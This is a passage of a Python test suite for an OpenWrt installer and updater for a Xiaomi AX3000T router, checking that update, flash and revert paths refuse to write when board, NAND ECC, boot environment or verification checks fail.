        return not (r.pivots or r.flash or box.launched or r.uploads)

    for tag, route in (("v2.1.3", "in place"), ("v1.14", "through the RAM installer")):
        box = _UpdateBox(installed="v2.1.4", nand=eight, t_result="accepts")
        r = _run_update(box, wired, tag=tag, forced_ecc=4)
        check(f"an 8-bit unit is refused {tag} {route}, before anything is written",
              "forces 4-bit" in (r.error or "") and "v2.1.4" in r.error
              and untouched(box, r), r.error or "no error")
    box = _UpdateBox(installed="v2.1.4", nand=eight, t_result="accepts")
    r = _run_update(box, wired, tag="v2.1.5", forced_ecc=None)
    check("an 8-bit unit takes a release that follows the chip",
          r.error is None and box.launched, r.error or "")
    box = _UpdateBox(installed="v2.1.4", nand=eight, t_result="accepts")
    r = _run_update(box, wired, tag="v2.1.5")
    check("an 8-bit unit is refused a release whose device tree cannot be read",
          "cannot be read" in (r.error or "") and untouched(box, r), r.error or "no error")
    box = _UpdateBox(installed="v2.1.4", t_result="accepts")
    r = _run_update(box, wired, tag="v2.1.3", forced_ecc=4)
    check("a 4-bit unit still goes back to v2.1.3", r.error is None and box.launched,
          r.error or "")
    box = _UpdateBox(installed="v2.1.4", nand="ecc_strength \noobsize \n", t_result="accepts")
    r = _run_update(box, wired, tag="v2.1.3", forced_ecc=4)
    check("an unreadable NAND geometry stops the update",
          "could not read the NAND" in (r.error or "") and untouched(box, r),
          r.error or "no error")

    def run_revert(rootfs, nand, strength):
        with tempfile.TemporaryDirectory() as tmp, contextlib.ExitStack() as stack:
            images = _ecc_images(tmp, strength)
            pivot = mock.Mock(side_effect=RuntimeError("pivot reached"))
            for target, name, value in (
                    (release, "resolve", mock.Mock(return_value=_fake_release("v2.1.3"))),
                    (revert, "verified_ram_images", mock.Mock(return_value=(
                        images["initramfs_ubi"]["path"], images["initramfs_itb"]["path"]))),
                    (restore, "carve", mock.Mock(return_value=(b"", "x", True))),
                    (restore, "inspect", mock.Mock()),
                    (restore, "require_trusted_image", mock.Mock()),
                    (install, "check_is_openwrt_ram", mock.Mock()),
                    (install, "require_host_tools", mock.Mock()),
                    (install, "ssh", mock.Mock(return_value=(0, nand))),
                    (revert, "state_of", mock.Mock(return_value=("board", rootfs))),
                    (revert, "require_nand_support", mock.Mock(return_value="ok")),
                    (revert, "pivot_to_ram", pivot),
                    (restore, "check_target",
                     mock.Mock(side_effect=RuntimeError("restore reached")))):
                stack.enter_context(mock.patch.object(target, name, value))
            stack.enter_context(mock.patch.object(
                sys, "argv", ["revert.py", "--device", "rd03v2", "stock.bin",
                              "--host", "192.168.1.1", "--yes"]))
            stack.enter_context(contextlib.redirect_stdout(io.StringIO()))
            try:
                revert.main()
            except (RuntimeError, install.Abort) as exc:
                return exc, pivot.called
        return None, pivot.called

    exc, pivoted = run_revert("overlay", eight, 4)
    check("revert refuses a RAM image that cannot read an 8-bit unit, before the pivot",
          isinstance(exc, install.NandUnreadable) and not pivoted
          and revert.is_reported_failure(exc), repr(exc)[:90])
    exc, pivoted = run_revert("overlay", eight, None)
    check("revert pivots an 8-bit unit with a RAM image that follows the chip",
          pivoted and str(exc) == "pivot reached", repr(exc)[:90])
    exc, pivoted = run_revert("overlay", NAND_4BIT, 4)
    check("revert pivots a 4-bit unit with any RAM image",
          pivoted and str(exc) == "pivot reached", repr(exc)[:90])
    exc, pivoted = run_revert("tmpfs", eight, 4)
    check("revert from a running RAM system does not look at a RAM image it won't use",
          not pivoted and str(exc) == "restore reached", repr(exc)[:90])


def test_updater_in_place():
    import contextlib
    print("\n[updater: v2 to v2 is an in-place sysupgrade]")
    wired = ["--interface", "eth0"]

    box = _UpdateBox(installed="v2.1.2", t_result="refuses")
    r = _run_update(box, wired)
    line = _sysupgrade_command(r.launcher) or ""
    check("an installed v2 release updates in place, not through the RAM installer",
          r.error is None and r.pivots == 0 and r.flash is None and box.launched,
          r.error or "")
    check("v2.1.2's refusal, and nothing else, gets -F once",
          box.forced_checks == 1 and " -F " in line, line)
    check("settings are kept: no -n, and no stale archive pushed with -f",
          " -n " not in line and "-f " not in line and "/tmp/cfg.tar.gz" not in r.uploads,
          line)
    check("a kept configuration is verified on the same host, on the new revision",
          r.verified == {"host": "fe80::1%eth0", "interface": None, "fallback": None,
                         "revision": "r0+new", "host_iface": "eth0",
                         "router_mac": "aa:bb:cc:dd:ee:ff"}, str(r.verified))
    check("the manifest pins the host, the revision and the boot before launch",
          all((r.final_manifest or {}).get(k) == v for k, v in (
              ("verify_host", "fe80::1%eth0"), ("expected_revision", "r0+new"),
              ("boot_id", "boot-1"), ("router_mac", "aa:bb:cc:dd:ee:ff"))),
          str({k: (r.final_manifest or {}).get(k) for k in
               ("verify_host", "expected_revision", "boot_id", "router_mac")}))
    check("the run's manifest ends at flash-complete",
          r.final_phase == "flash-complete", str(r.final_phase))

    box = _UpdateBox(installed="v2.1.3", t_result="accepts")
    r = _run_update(box, wired)
    line = _sysupgrade_command(r.launcher) or ""
    check("a release that allows it gets a plain sysupgrade, without -F",
          r.error is None and box.launched and box.forced_checks == 0
          and " -F " not in line, line)

    box = _UpdateBox(installed="v2.1.2", t_result="objects")
    r = _run_update(box, wired)
    check("any other objection from sysupgrade -T stops before the launch",
          not box.launched and box.forced_checks == 0
          and "rejected" in (r.error or ""), r.error or "")

    box = _UpdateBox(installed="v2.1.2")
    r = _run_update(box, wired + ["--no-keep-settings"])
    line = _sysupgrade_command(r.launcher) or ""
    check("a clean in-place update passes -n and verifies on the interface",
          r.error is None and " -n " in line and (r.verified or {}).get("host") is None
          and (r.verified or {}).get("interface") == "eth0"
          and (r.verified or {}).get("fallback") == devices.RD03V2.openwrt_host,
          f"{line} {r.verified}")

    box = _UpdateBox(installed="v2.1.2")
    r = _run_update(box, wired + ["--config-backup", "GOOD_BACKUP"])
    line = _sysupgrade_command(r.launcher) or ""
    check("--config-backup is restored with -f on the in-place route",
          r.error is None and "-f /tmp/cfg.tar.gz" in line
          and "/tmp/cfg.tar.gz" in r.uploads, line)

    print("\n[updater: everything else still goes through the RAM installer]")
    for installed, why in (("v1.14", "an installed v1.x"),
                           (None, "a system without a release stamp"),
                           ("DEV-test-b1", "a development build")):
        box = _UpdateBox(installed=installed)
        r = _run_update(box, wired)
        check(f"{why} takes the RAM installer", r.pivots == 1 and not box.launched,
              r.error or "")
    box = _UpdateBox(installed="v2.1.3")
    r = _run_update(box, wired, tag="v1.14")
    check("going back to v1.x takes the RAM installer",
          r.pivots == 1 and not box.launched, r.error or "")
    box = _UpdateBox(installed="v2.1.3")
    r = _run_update(box, wired + ["--via-ram-installer"])
    check("--via-ram-installer forces the RAM installer",
          r.pivots == 1 and not box.launched, r.error or "")

    box = _UpdateBox(installed="v2.1.2", memory=1000)
    r = _run_update(box, wired)
    check("too little memory for an in-place update is refused before any write",
          _wrote_nothing(box, r) and not box.launched and "memory" in (r.error or ""),
          r.error or "")

    print("\n[updater: in-place failure paths]")
    box = _UpdateBox(installed="v2.1.2", stamp_rc=255)
    r = _run_update(box, wired)
    check("an unreadable release stamp stops pre-flight instead of picking a route",
          _wrote_nothing(box, r) and r.pivots == 0 and "rd03v2-release" in (r.error or ""),
          r.error or "")

    box = _UpdateBox(installed="v2.1.2", bad_image=True)
    r = _run_update(box, wired)
    check("a damaged upload stops before the launch and is removed",
          not box.launched and box.cleaned and "sha256" in (r.error or ""), r.error or "")

    box = _UpdateBox(installed="v2.1.2", t_force_rc=1)
    r = _run_update(box, wired)
    check("a -T -F rejection stops before the launch and is removed",
          not box.launched and box.cleaned and "-T -F rejected" in (r.error or ""),
          r.error or "")

    box = _UpdateBox(installed="v2.1.2", boot_rc=124)
    r = _run_update(box, wired)
    check("a timed-out boot id read stops before upload and launch",
          not box.launched and "cannot read" in (r.error or "")
          and "boot id" in (r.error or "") and "timed out after 120s" in (r.error or ""),
          r.error or "")

    box = _UpdateBox(installed="v2.1.2", t_result="objects")
    r = _run_update(box, wired)
    check("a real -T objection leaves nothing in the router's RAM", box.cleaned)

    box = _UpdateBox(installed="v2.1.2")
    real_answer = box.answer
    def slow_answer(cmd):
        if cmd.startswith("sysupgrade -T"):
            raise subprocess.TimeoutExpired(cmd, 300)
        return real_answer(cmd)
    box.answer = slow_answer
    try:
        r = _run_update(box, wired)
        escaped = None
    except subprocess.TimeoutExpired as exc:
        escaped = exc
    check("a timeout before the launch still frees the router's RAM",
          box.cleaned and not box.launched and escaped is not None, repr(escaped))

    box = _UpdateBox(installed="v2.1.3", t_result="refuses")
    r = _run_update(box, wired)
    check("only v2.0.0 to v2.1.2 may be forced: a newer release's refusal stops",
          not box.launched and box.forced_checks == 0 and "rejected" in (r.error or ""),
          r.error or "")

    box = _UpdateBox(installed="v2.1.2")
    r = _run_update(box, wired, verify_fails=True)
    check("a failed check after launch says how to continue, and does not clean up",
          box.launched and not box.cleaned and r.final_phase == "flash-started"
          and "verification-only continuation" in r.output
          and "--verify-interface" not in r.output.split("verification-only continuation")[-1],
          r.output[-400:])

    box = _UpdateBox(installed="v2.1.2", reboots=False)
    r = _run_update(box, wired)
    check("an update that never rebooted is not reported as done",
          box.launched and "same boot id" in (r.error or "")
          and r.final_phase == "flash-started", r.error or "")

    print("\n[install --verify-only: an in-place run goes back to its host]")
    box = _UpdateBox(installed="v2.1.2", password="pw")
    r = _run_update(box, wired + ["--root-password", "pw"], verify_fails=True)
    manifest = dict(r.final_manifest or {})
    seen = {}
    def record_verify(profile, interface=None, fallback=None, host=None,
                      deadline_s=600, router_mac=None, expected_revision="",
                      host_iface=None):
        seen.update(host=host, interface=interface, revision=expected_revision,
                    host_iface=host_iface, router_mac=router_mac)
        return host
    with tempfile.TemporaryDirectory() as tmp:
        path = os.path.join(tmp, "resume.json")
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(manifest, fh)
        os.chmod(path, 0o600)
        saved = install.SSH_PASSWORDS[:]
        try:
            with mock.patch.object(install, "verify_permanent_system", record_verify), \
                    mock.patch.object(install, "require_new_boot",
                                      lambda h, b: seen.update(boot=b)), \
                    mock.patch.object(install, "require_host_tools"), \
                    mock.patch.object(install, "detect_transport", return_value="wired"), \
                    mock.patch.object(install.chain, "local_interface", return_value="eth0"), \
                    contextlib.redirect_stdout(io.StringIO()):
                install.main(["--verify-only", path, "--root-password", "pw"])
            error = None
        except (install.Abort, SystemExit) as exc:
            error = str(exc)
        finally:
            install.SSH_PASSWORDS[:] = saved
            chain.set_log_sink(None)
    check("the pinned host, revision and boot are checked, not the interface",
          error is None and seen.get("host") == "fe80::1%eth0"
          and seen.get("interface") is None and seen.get("revision") == "r0+new"
          and seen.get("boot") == "boot-1" and seen.get("host_iface") == "eth0",
          f"{error} {seen}")

    print("\n[verify_permanent_system: a pinned host on the router's cable]")
    calls = []
    def record_check(host, router_iface=None, router_mac=None):
        calls.append(router_iface)
    def answer(host, cmd, timeout=120, check=True, passwords=None):
        if "board_name" in cmd:
            return 0, devices.RD03V2.openwrt_board
        if "rootfs_type" in cmd:
            return 0, "overlay"
        return 0, _UpdateBox.MTD
    saved = install.SSH_PASSWORDS[:]
    try:
        with mock.patch.object(install, "check_is_openwrt_ram", record_check), \
                mock.patch.object(install, "ssh", answer), \
                mock.patch.object(install, "permanent_system_matches", return_value=True), \
                mock.patch.object(install, "require_expected_revision"), \
                contextlib.redirect_stdout(io.StringIO()):
            install.SSH_PASSWORDS[:] = [""]
            install.verify_permanent_system(devices.RD03V2, host="192.168.1.1",
                                            host_iface="eth0", deadline_s=5)
            install.SSH_PASSWORDS[:] = ["", "secret"]
            install.verify_permanent_system(devices.RD03V2, host="192.168.1.1",
                                            host_iface="eth0", deadline_s=5)
            install.verify_permanent_system(devices.RD03V2, host="192.168.1.1",
                                            host_iface="eth0", deadline_s=5,
                                            router_mac="aa:bb:cc:dd:ee:ff")
    finally:
        install.SSH_PASSWORDS[:] = saved
    check("without a password the gateway on the router's cable is accepted",
          calls[:1] == ["eth0"], str(calls))
    check("with a password it needs the router's MAC",
          calls[1:3] == [None, "eth0"], str(calls))

    import updater as _updater
    check("only v2.0.0 to v2.1.2 carry the refusal",
          _updater.carries_the_refusal("v2.0.0") and _updater.carries_the_refusal("v2.1.2")
          and not _updater.carries_the_refusal("v2.1.3")
          and not _updater.carries_the_refusal("v1.14")
          and not _updater.carries_the_refusal("DEV-x"))
    refused = ("Wed Nov 11 21:18:50 BRT 2026 upgrade: Boot the initramfs image and "
               "run sysupgrade from there.\nImage check failed.")
    check("the refusal alone is recognised", _updater.only_the_in_place_refusal(refused))
    check("an empty -T answer is not taken for the refusal",
          not _updater.only_the_in_place_refusal(""))
    check("a refusal next to a board mismatch is not",
          not _updater.only_the_in_place_refusal(
              refused + "\nDevice xiaomi,other not supported by this image"))
    check("v2 tags are recognised and DEV builds are not",
          _updater.is_v2_release("v2.1.2") and _updater.is_v2_release("v2.0.0")
          and not _updater.is_v2_release("v1.14")
          and not _updater.is_v2_release("DEV-inplace-b1")
          and not _updater.is_v2_release(""))


def test_install_failure_hint():
    print("\n[install: a failure says how to continue]")
    import channel as ch
    check("a lost shell is a plain failure, not a traceback",
          ch.ChannelError in install.CLEAN_ERRORS)
    with tempfile.TemporaryDirectory() as tmp:
        path = os.path.join(tmp, "resume.json")
        def hint_at(phase, **fields):
            install._write_resume_data(
                path, {"version": 1, "phase": phase, **fields})
            return install.continuation_hint(path) or ""
        check("after pre-flight the same manifest resumes",
              "--resume-manifest" in hint_at("preflight-complete")
              and "--stage" not in hint_at("preflight-complete"))
        check("after the pivot it goes straight to the flash stage",
              "--stage flash --resume-manifest" in hint_at("pivot-complete"))
        check("before the root shell is up nothing is promised",
              hint_at("prepared") == "")
        rooted = hint_at("prepared", root_shell_up=True)
        check("after the root shell is up the hint reuses it",
              "--resume-manifest" in rooted and "--skip-exploit" in rooted,
              rooted)
        import shlex
        tokens = shlex.split(rooted.splitlines()[0])
        start = next(i for i, token in enumerate(tokens)
                     if token.endswith("install.py"))
        parsed = install.parse_args(tokens[start + 1:])
        check("the hint's command is one argparse accepts",
              parsed.resume_manifest == path and parsed.skip_exploit, rooted)
        install._ACTIVE_STAGE = "preflight"
        try:
            staged = hint_at("prepared", root_shell_up=True)
        finally:
            install._ACTIVE_STAGE = None
        check("a one-stage run keeps its stage in the hint",
              "--stage preflight" in staged and "--skip-exploit" in staged,
              staged)
        check("a marker does not change the later pre-flight hint",
              "--skip-exploit" not in hint_at("preflight-complete",
                                              root_shell_up=True))
        check("after sysupgrade starts, flash() has said what to do",
              hint_at("flash-started") == "")
    check("no manifest, no hint", install.continuation_hint("/nonexistent/resume.json") is None)

    lost = install.RouterNotFound("nothing appeared on Ethernet within 420s")
    with tempfile.TemporaryDirectory() as tmp:
        path = os.path.join(tmp, "resume.json")
        def hint_for(transport, error):
            install._write_resume_data(path, {"version": 1, "phase": "pivot-complete",
                                              "transport": transport})
            return install.continuation_hint(path, error=error) or ""
        wired = hint_for("wired", lost)
        check("a wired install that lost the RAM system asks about the WAN port",
              "WAN, the leftmost port" in wired and "LAN2, LAN3, LAN4" in wired
              and "--stage flash --resume-manifest" in wired
              and wired.index("--stage flash") < wired.index("WAN,"), wired)
        check("over Wi-Fi the cable is not the suspect",
              "LAN2" not in hint_for("wifi", lost))
        check("another failure after the pivot does not blame the cable",
              "LAN2" not in hint_for("wired", install.Abort("board_name is 'x'")))
    # Both places that give up on the RAM system raise what the hint keys on.
    clock = itertools.chain([0, 0], itertools.repeat(10_000))
    with mock.patch.object(install, "discover_linklocal",
                           side_effect=install.Abort("no neighbours")), \
            mock.patch.object(install.time, "time", side_effect=lambda: next(clock)), \
            mock.patch.object(install.time, "sleep"), \
            mock.patch("builtins.print"):
        try:
            install.wait_and_discover("eth0")
            lost = None
        except install.Abort as e:
            lost = e
    check("rediscovery that finds nothing raises RouterNotFound",
          isinstance(lost, install.RouterNotFound) and "no neighbours" in str(lost),
          repr(lost))
    with mock.patch.object(install, "wait_for_openwrt", return_value=False), \
            mock.patch("builtins.print"):
        try:
            install.flash("h", _fake_release("v2.1.4"), {}, True, devices.RD03V2,
                          "images", transport="wired", verify_interface="eth0",
                          router_iface="eth0")
            lost = None
        except install.Abort as e:
            lost = e
    check("a RAM system that never answers ssh raises RouterNotFound",
          isinstance(lost, install.RouterNotFound), repr(lost))


def test_log_sink_failure():
    print("\n[a transcript that can't be written doesn't stop the run (#12)]")
    import chain

    class Gone:
        writes = 0

        def write(self, _text):
            Gone.writes += 1
            raise FileNotFoundError(2, "No such file or directory")

        def flush(self):
            pass

    printed = []
    with mock.patch.object(chain, "_LOG_SINK", Gone()), \
            mock.patch("builtins.print", side_effect=lambda *a, **k: printed.append(a[0])):
        try:
            chain.log("first")
            chain.log("second")
            raised = None
        except Exception as e:                                   # noqa: BLE001
            raised = e
        dropped = chain._LOG_SINK is None
    check("a failed transcript write does not raise", raised is None, repr(raised))
    check("the line still reaches the console, and so does the next one",
          printed[0] == "first" and "second" in printed, str(printed))
    check("it warns once and stops writing to the transcript",
          dropped and Gone.writes == 1
          and sum("transcript can no longer be written" in p for p in printed) == 1,
          str(printed))


def test_root_shell_marker_is_best_effort():
    print("\n[a manifest that cannot record the root shell does not raise (#12)]")
    import install

    warnings = []
    with tempfile.TemporaryDirectory() as tmp:
        path = os.path.join(tmp, "resume.json")
        install._write_resume_data(path, {"version": 1, "phase": "prepared"})
        broken = os.path.join(tmp, "broken.json")
        with open(broken, "wb") as output:
            output.write(b"\xff\xfe")
        with mock.patch.object(install, "log",
                               side_effect=lambda msg: warnings.append(msg)):
            install.record_root_shell(os.path.join(tmp, "gone", "resume.json"))
            install.record_root_shell(broken)
            with mock.patch.object(install, "_write_resume_data",
                                   side_effect=OSError("disk full")):
                install.record_root_shell(path)
    check("a manifest that cannot be read or written does not raise",
          len(warnings) == 3, str(warnings))
    check("each failure says the marker was skipped",
          all("could not record the root shell" in msg for msg in warnings),
          str(warnings))


def test_boot_env_gate():
    print("\n[flash stage: OpenWrt must read the boot environment (issue #7)]")
    import revert
    check("an empty flash_type is not padded into a part code",
          release.normalise_flash_type("") == ""
          and release.normalise_flash_type(" 0x ") == ""
          and release.normalise_flash_type("0xBE") == "be")
    ok, why = release.check_nand(None, None, None, flash_type="")
    check("an empty flash_type is 'not identified', never 0x00",
          not ok and "not identified" in why and "0x00" not in why, why)

    def runner(answers):
        def run(cmd):
            for key, answer in answers.items():
                if key in cmd:
                    return answer
            return 0, ""
        return run

    def outcome(answers):
        try:
            return install.openwrt_flash_type(runner(answers))
        except install.Abort as e:
            return e

    check("a readable environment yields its flash_type",
          outcome({"fw_printenv": (0, "flash_type=be\nfw_rc=0")}) == "be")
    # What the reporter's RAM system answered, verbatim.
    reporter = ("Warning: Bad CRC, using default environment\n"
                '## Error: "flash_type" not defined\nfw_rc=1')
    config = "/dev/mtd10 0x0 0x10000 0x20000"
    e = outcome({"fw_printenv": (0, reporter), "fw_env.config": (0, config)})
    check("issue #7: a bad CRC stops the flash stage and names the config",
          isinstance(e, install.BootEnvUnreadable) and config in str(e)
          and "0x00" not in str(e), str(e)[:100])
    e = outcome({"fw_printenv": (0, "Warning: Bad CRC, using default "
                                    "environment\nflash_type=11\nfw_rc=0"),
                 "fw_env.config": (0, config)})
    check("a bad CRC stops it even when the default environment has a value",
          isinstance(e, install.BootEnvUnreadable), repr(e))
    e = outcome({"fw_printenv": (0, '## Error: "flash_type" not defined\n'
                                    "fw_rc=1")})
    check("a readable environment without flash_type is refused, not guessed",
          isinstance(e, install.Abort)
          and not isinstance(e, install.BootEnvUnreadable)
          and "no flash_type" in str(e), repr(e))
    e = outcome({"fw_printenv": (255, "ssh: connect to host h: "
                                      "Connection refused")})
    check("a lost link is not read as an answer",
          isinstance(e, install.Abort) and "could not read" in str(e), repr(e))

    with tempfile.TemporaryDirectory() as tmp:
        path = os.path.join(tmp, "resume.json")
        install._write_resume_data(path, {"version": 1, "phase": "pivot-complete"})
        check("a bad CRC offers no resume, which would stop at the same place",
              install.continuation_hint(
                  path, error=install.BootEnvUnreadable("x")) is None
              and install.continuation_hint(path, error=install.Abort("x")))

    mtd = ('mtd18: 02400000 00020000 "ubi_kernel"\n'
           'mtd19: 05180000 00020000 "rootfs"\n')

    def flash_with(ram_ft, recorded):
        def fake_ssh(_host, cmd, timeout=120, check=True, passwords=None):
            if "board_name" in cmd:
                return 0, devices.RD03V2.openwrt_board
            if "rootfs_type" in cmd:
                return 0, "tmpfs"
            if "/proc/mtd" in cmd:
                return 0, mtd
            if "fw_printenv" in cmd:
                return 0, f"flash_type={ram_ft}\nfw_rc=0"
            if "/sys/class/mtd/mtd0/" in cmd:
                return 0, NAND_4BIT
            return 0, ""
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "resume.json")
            data = {"version": 1, "phase": "pivot-complete"}
            if recorded:
                data["flash_type"] = recorded
            install._write_resume_data(path, data)
            with mock.patch.object(install, "wait_for_openwrt",
                                   return_value=True), \
                    mock.patch.object(install, "ssh", side_effect=fake_ssh), \
                    mock.patch.object(install, "neighbour_mac",
                                      return_value=None), \
                    mock.patch.object(install, "require_permanent_nand_support",
                                      side_effect=install.Abort("gate reached")
                                      ) as gate:
                try:
                    install.flash("h", None, {}, True, devices.RD03V2,
                                  "images", manifest_path=path,
                                  transport="wired", verify_interface="eth0",
                                  router_iface="eth0")
                    return "no abort", gate.call_args
                except install.Abort as e:
                    return str(e), gate.call_args

    msg, gate = flash_with("be", "11")
    check("flash refuses when OpenWrt and stock read different flash_types",
          "stock reported 0x11" in msg and gate is None, msg[:90])
    msg, gate = flash_with("11", "11")
    check("a matching flash_type goes on to the NAND gate",
          msg == "gate reached" and gate.args[0] == "11", msg[:90])
    msg, gate = flash_with("11", None)
    check("a manifest without flash_type is not held against the run",
          msg == "gate reached", msg[:90])

    def flash_nand(sysfs, images=None):
        def fake_ssh(_host, cmd, timeout=120, check=True, passwords=None):
            if "board_name" in cmd:
                return 0, devices.RD03V2.openwrt_board
            if "rootfs_type" in cmd:
                return 0, "tmpfs"
            if "/proc/mtd" in cmd:
                return 0, mtd
            if "/sys/class/mtd/mtd0/" in cmd:
                return 0, sysfs
            if "fw_printenv" in cmd:
                return 0, "flash_type=11\nfw_rc=0"
            return 0, ""
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "resume.json")
            install._write_resume_data(path, {"version": 1, "phase": "pivot-complete"})
            with mock.patch.object(install, "wait_for_openwrt", return_value=True), \
                    mock.patch.object(install, "ssh", side_effect=fake_ssh), \
                    mock.patch.object(install, "neighbour_mac", return_value=None), \
                    mock.patch.object(install, "require_permanent_nand_support",
                                      side_effect=install.Abort("gate reached")):
                try:
                    install.flash("h", _fake_release("v2.1.3"), images or {}, True,
                                  devices.RD03V2,
                                  "images", manifest_path=path, transport="wired",
                                  verify_interface="eth0", router_iface="eth0")
                    return None
                except install.Abort as e:
                    return e

    ram8 = "ecc_strength 8\noobsize 128\nwritesize 2048\n"
    with tempfile.TemporaryDirectory() as d:
        chip = _ecc_images(d, None)
        e = flash_nand("ecc_strength 4\noobsize 128\nwritesize 2048\n", images=chip)
        check("flash stage: an 8-bit unit read with 4-bit is refused",
              isinstance(e, install.NandUnreadable) and "4-bit" in str(e)
              and "power-cycling" in str(e)
              and install.continuation_hint(error=e) is None, str(e)[:90])
        e = flash_nand(ram8, images=chip)
        check("flash stage: an 8-bit unit read with 8-bit goes on to the NAND gate",
              str(e) == "gate reached", str(e)[:90])
        forcing = os.path.join(d, "f4")
        os.mkdir(forcing)
        e = flash_nand(ram8, images=_ecc_images(forcing, None, 4))
        check("flash stage: a sysupgrade image forcing 4-bit is refused on an 8-bit "
              "unit even under an 8-bit RAM system",
              isinstance(e, install.NandUnreadable) and "forces 4-bit" in str(e),
              str(e)[:90])
        e = flash_nand(ram8, images={})
        check("flash stage: no sysupgrade image to check fails closed on an 8-bit unit",
              isinstance(e, install.NandUnreadable), str(e)[:90])
    e = flash_nand(NAND_4BIT)
    check("flash stage: a 4-bit unit goes on without any image check",
          str(e) == "gate reached", str(e)[:90])
    e = flash_nand("ecc_strength \noobsize \nwritesize \n")
    check("flash stage: unreadable NAND geometry fails closed before sysupgrade",
          isinstance(e, install.Abort) and "could not read the NAND" in str(e),
          str(e)[:90])
    e = flash_nand("ecc_strength 4\noobsize \nwritesize 2048\n")
    check("flash stage: a partial NAND reading fails closed too",
          isinstance(e, install.Abort) and "could not read the NAND" in str(e),
          str(e)[:90])

    def revert_ssh(_host, cmd, timeout=120, check=True, passwords=None):
        if "fw_printenv" in cmd:
            return 0, reporter
        return 0, config
    with mock.patch.object(install, "ssh", side_effect=revert_ssh), \
            mock.patch.object(install, "require_permanent_nand_support") as gate:
        try:
            revert.require_nand_support("h", None, devices.RD03V2, "images")
            check("revert refuses a unit whose environment OpenWrt cannot "
                  "read", False)
        except install.BootEnvUnreadable:
            check("revert refuses a unit whose environment OpenWrt cannot "
                  "read", not gate.called)


def test_dtbread():
    print("\n[dtbread: what a release's device tree says about NAND ECC]")
    import dtbread
    import re
    check("a forced strength is read from the spi-nand node",
          dtbread.spi_nand_ecc(_nand_dtb(4)) == 4)
    check("no strength means the driver follows the chip",
          dtbread.spi_nand_ecc(_nand_dtb(None)) is None)
    check("a FIT's embedded device tree is found",
          dtbread.fit_dtbs(_fit(_nand_dtb(4))) == [_nand_dtb(4)])
    for name, blob in (("garbage", b"\x00" * 64), ("truncated", _nand_dtb(4)[:50]),
                       ("compressed dtb", _fit(_nand_dtb(4), b"gzip\0")),
                       ("no spi-nand node", _fdt_blob({"/": {}}))):
        try:
            if name in ("compressed dtb",):
                dtbread.fit_dtbs(blob)
            else:
                dtbread.spi_nand_ecc(blob)
            check(f"{name} is refused, not guessed", False)
        except dtbread.DtbError:
            check(f"{name} is refused, not guessed", True)
    with tempfile.TemporaryDirectory() as d:
        check("a release whose images agree reports their strength",
              dtbread.release_nand_ecc(_ecc_images(d, None)) is None
              and dtbread.release_nand_ecc(_ecc_images(d, 4)) == 4)
        try:
            dtbread.release_nand_ecc(_ecc_images(d, None, 4))
            check("images that disagree are refused", False)
        except dtbread.DtbError:
            check("images that disagree are refused", True)
    import random
    rng = random.Random(7)
    seeds = [_nand_dtb(4), _nand_dtb(None), _fit(_nand_dtb(4))]
    escaped = []
    for i in range(3000):
        blob = bytearray(rng.choice(seeds))
        for _ in range(rng.randint(1, 4)):
            blob[rng.randrange(len(blob))] = rng.randrange(256)
        if rng.random() < 0.2:
            del blob[rng.randrange(len(blob)):]
        try:
            dtbread.spi_nand_ecc(bytes(blob)) if i % 2 else dtbread.fit_dtbs(bytes(blob))
        except dtbread.DtbError:
            pass
        except Exception as exc:                                  # noqa: BLE001
            escaped.append(f"{type(exc).__name__}: {exc}")
    check("3000 corrupted device trees raise DtbError or parse, nothing else",
          not escaped, "; ".join(escaped[:3]))
    # The real release assets, when a checkout has them next to it.
    dirs = [x for x in os.environ.get("RD03V2_RELEASE_DIRS", "").split(os.pathsep) if x]
    if not dirs:
        print("  [skip] real release images -- set RD03V2_RELEASE_DIRS=dir[:dir]")
    prefix = "openwrt-qualcommax-ipq50xx-xiaomi_mi-router-ax3000t-v2-"
    for d in dirs:
        imgs = {"initramfs_itb": {"path": os.path.join(d, prefix + "initramfs-uImage.itb")},
                "sysupgrade": {"path": os.path.join(d, prefix + "squashfs-sysupgrade.bin")}}
        with open(os.path.join(d, "version.buildinfo")) as fh:
            revision = fh.read().strip()
        m = re.search(r"v(\d+)\.(\d+)\.(\d+)", os.path.basename(d))
        want = 4 if m and tuple(map(int, m.groups())) <= (2, 1, 3) else None
        check(f"real release {os.path.basename(d)} ({revision}) forces {want}",
              m is not None and dtbread.release_nand_ecc(imgs) == want,
              str(dtbread.release_nand_ecc(imgs)))
        print(f"    {os.path.basename(d)}: forces {dtbread.release_nand_ecc(imgs)}")


def _wrote_nothing(box, outcome):
    return outcome.pivots == 0 and outcome.flash is None and not any(
        "sysupgrade -b" in cmd for cmd in box.commands)


def test_updater():
    print("\n[updater: nothing is written unless every gate passes]")
    wired = ["--interface", "eth0"]

    box = _UpdateBox()
    r = _run_update(box, wired, nand=(False, "this release cannot drive this flash"))
    check("the NAND gate runs before any write", _wrote_nothing(box, r)
          and "cannot drive" in (r.error or ""), r.error or "")

    box = _UpdateBox(board="some,other-router")
    r = _run_update(box, wired)
    check("another board is refused", _wrote_nothing(box, r) and "board_name" in (r.error or ""))

    box = _UpdateBox(board_rc=1)
    r = _run_update(box, wired)
    check("a failing board_name fails closed", _wrote_nothing(box, r) and r.error is not None)

    box = _UpdateBox(mtd='mtd3: 02400000 00020000 "kernel"\n')
    r = _run_update(box, wired)
    check("an MTD merely named 'kernel' is not ubi_kernel",
          _wrote_nothing(box, r) and "partition map" in (r.error or ""))

    box = _UpdateBox(attached="18")
    r = _run_update(box, wired)
    check("a ubi_kernel with a UBI attached is refused",
          _wrote_nothing(box, r) and "attached" in (r.error or ""))

    box = _UpdateBox(attached="")
    r = _run_update(box, wired)
    check("unreadable UBI attachments fail closed",
          _wrote_nothing(box, r) and "mtd_num" in (r.error or ""))

    box = _UpdateBox(memory=1000)
    r = _run_update(box, wired)
    check("too little memory for the upload is refused",
          _wrote_nothing(box, r) and "memory" in (r.error or ""))

    box = _UpdateBox(password="set-by-owner")
    r = _run_update(box, wired)
    check("a refused password stops at pre-flight and says what to do",
          _wrote_nothing(box, r) and "--root-password" in (r.error or "")
          and "keys only" in r.error)

    box = _UpdateBox()
    r = _run_update(box, ["--host", "192.168.1.1", "--root-password", "secret"] + wired,
                    routes=[("192.168.1.1", "eth0")])
    check("this host's own gateway never gets offered the password",
          _wrote_nothing(box, r) and not box.offered and "gateway" in (r.error or ""),
          r.error or "")

    box = _UpdateBox()
    r = _run_update(box, wired, backup="garbage")
    check("an unreadable config backup stops before the pivot",
